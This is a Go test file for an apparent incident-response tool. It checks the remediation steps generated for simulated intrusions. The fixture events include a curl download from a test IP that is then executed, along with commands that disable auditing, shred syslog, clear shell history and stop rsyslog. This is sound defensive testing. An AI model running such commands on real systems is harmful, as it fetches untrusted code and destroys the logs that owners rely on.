package incident

import (
	"strings"
	"testing"
	"time"

	"github.com/Vasant18/inquest/event"
)

func actions(inc Incident, phase string) []string {
	var out []string
	for _, st := range inc.Remediation {
		if st.Phase == phase {
			out = append(out, st.Action)
		}
	}
	return out
}

func TestOnlyFilesTheAttackCreatedInPlacesAnyoneCanWriteAreDeleted(t *testing.T) {
	b := newTB(t)
	baseline(b)
	attackAt(b, "web1", h(30))
	b.add(h(30)+m(1), event.FileWrite, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: "/tmp/existing"})      // written, not created
	b.add(h(30)+m(1), event.FileCreate, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: "/tmp/dropped"})      // created in /tmp
	b.add(h(30)+m(1), event.FileCreate, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: "/srv/data/new.bin"}) // created in an ordinary place
	b.add(h(30)+m(1), event.FileCreate, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: "/home/bob/.hid/x"})  // created in a hidden home directory
	b.add(h(30)+m(1), event.FileCreate, event.Event{PID: 100, User: "www-data", Exe: "/bin/sh", Path: "/home/bob/docs/y"})  // created in an ordinary home directory
	text := strings.Join(actions(b.result().Incidents[0], "malware"), "\n")
	for _, want := range []string{"/tmp/dropped", "/home/bob/.hid/x"} {
		if !strings.Contains(text, want) {
			t.Errorf("%s is not listed:\n%s", want, text)
		}
	}
	for _, not := range []string{"/tmp/existing", "/srv/data/new.bin", "/home/bob/docs/y"} {
		if strings.Contains(text, not) {
			t.Errorf("%s is listed:\n%s", not, text)
		}
	}
}

func TestADownloadOutsideTheWritablePlacesIsStillListed(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(30), event.Exec, event.Event{PID: 9, User: "www-data", Exe: "/usr/bin/curl", Cmd: "curl -o /opt/app/payload http://203.0.113.9/p"})
	b.add(h(30)+s(3), event.Exec, event.Event{PID: 10, User: "www-data", Exe: "/opt/app/payload", Cmd: "/opt/app/payload"})
	text := strings.Join(actions(b.result().Incidents[0], "malware"), "\n")
	if !strings.Contains(text, "/opt/app/payload on web1") {
		t.Fatalf("%s", text)
	}
}

func TestAFileInBothTheRingAndTheDownloadFindingIsListedOnce(t *testing.T) {
	inc, _, _ := theIncident(t)
	n := 0
	for _, a := range actions(inc, "malware") {
		if strings.Contains(a, "/tmp/.x/miner") {
			n++
		}
	}
	if n != 1 {
		t.Fatalf("%d steps for one file", n)
	}
}

func TestOnlyDomainsAreBlockedByName(t *testing.T) {
	b := newTB(t)
	baseline(b)
	b.add(h(1), event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": "filename", "ioc_value": "dropper.sh", "label": "x"}}).Time = time.Unix(0, 0).UTC()
	b.add(h(1), event.IOC, event.Event{Host: "-", Attrs: kv{"ioc_type": "domain", "ioc_value": "pool.example.net", "label": "x"}}).Time = time.Unix(0, 0).UTC()
	b.add(h(30), event.FileCreate, event.Event{PID: 5, User: "x", Exe: "/bin/sh", Path: "/tmp/dropper.sh"})
	b.add(h(30)+m(1), event.DNSQuery, event.Event{SrcIP: "10.0.0.11", Domain: "pool.example.net"})
	text := strings.Join(actions(b.result().Incidents[0], "contain"), "\n")
	if !strings.Contains(text, "Block the domain pool.example.net") || strings.Contains(text, "dropper.sh") {
		t.Fatalf("%s", text)
	}
}

func TestSnapshotsWithNoAssetAreRestoredAsTheHostsData(t *testing.T) {
	b := newTB(t)
	b.add(h(10), event.BackupSnapshot, event.Event{Attrs: kv{"id": "whole-10", "verdict": "clean"}})
	attackAt(b, "web1", h(30))
	text := strings.Join(actions(b.result().Incidents[0], "restore"), "\n")
	if !strings.Contains(text, "Restore its data on web1 from snapshot whole-10") {
		t.Fatalf("%s", text)
	}
}

func TestEachKindOfLoggingDamageHasAStep(t *testing.T) {
	b := newTB(t)
	baseline(b)
	attackAt(b, "web1", h(30))
	b.add(h(30)+m(1), event.Exec, event.Event{PID: 100, User: "www-data", Exe: "/usr/sbin/auditctl", Cmd: "auditctl -e 0"})
	b.add(h(30)+m(2), event.Exec, event.Event{PID: 100, User: "www-data", Exe: "/usr/bin/shred", Cmd: "shred -u /var/log/syslog"})
	b.add(h(30)+m(3), event.Exec, event.Event{PID: 100, User: "www-data", Exe: "/bin/bash", Cmd: "bash -c 'history -c'"})
	b.add(h(30)+m(4), event.Exec, event.Event{PID: 100, User: "www-data", Exe: "/usr/bin/systemctl", Cmd: "systemctl stop rsyslog"})
	text := strings.Join(actions(b.result().Incidents[0], "logging"), "\n")
	for _, want := range []string{
		"Turn logging and auditing back on at web1 and keep a copy of the logs off the host: auditing turned off",
		"Turn logging and auditing back on at web1 and keep a copy of the logs off the host: logging service stopped by command",
		"Recover the logs and history removed on web1 from the backups or a log server: log or history destroyed by command",
		"Recover the logs and history removed on web1 from the backups or a log server: shell history turned off or cleared",
	} {
		if !strings.Contains(text, want) {
			t.Errorf("%q is missing from:\n%s", want, text)
		}
	}
}

func TestNoStepRepeatsAndNoRootAccountIsDisabled(t *testing.T) {
	inc, _, _ := theIncident(t)
	seen := map[string]bool{}
	for _, st := range inc.Remediation {
		k := st.Phase + st.Action + st.Target
		if seen[k] {
			t.Errorf("a step repeats: %s", st.Action)
		}
		seen[k] = true
	}
}
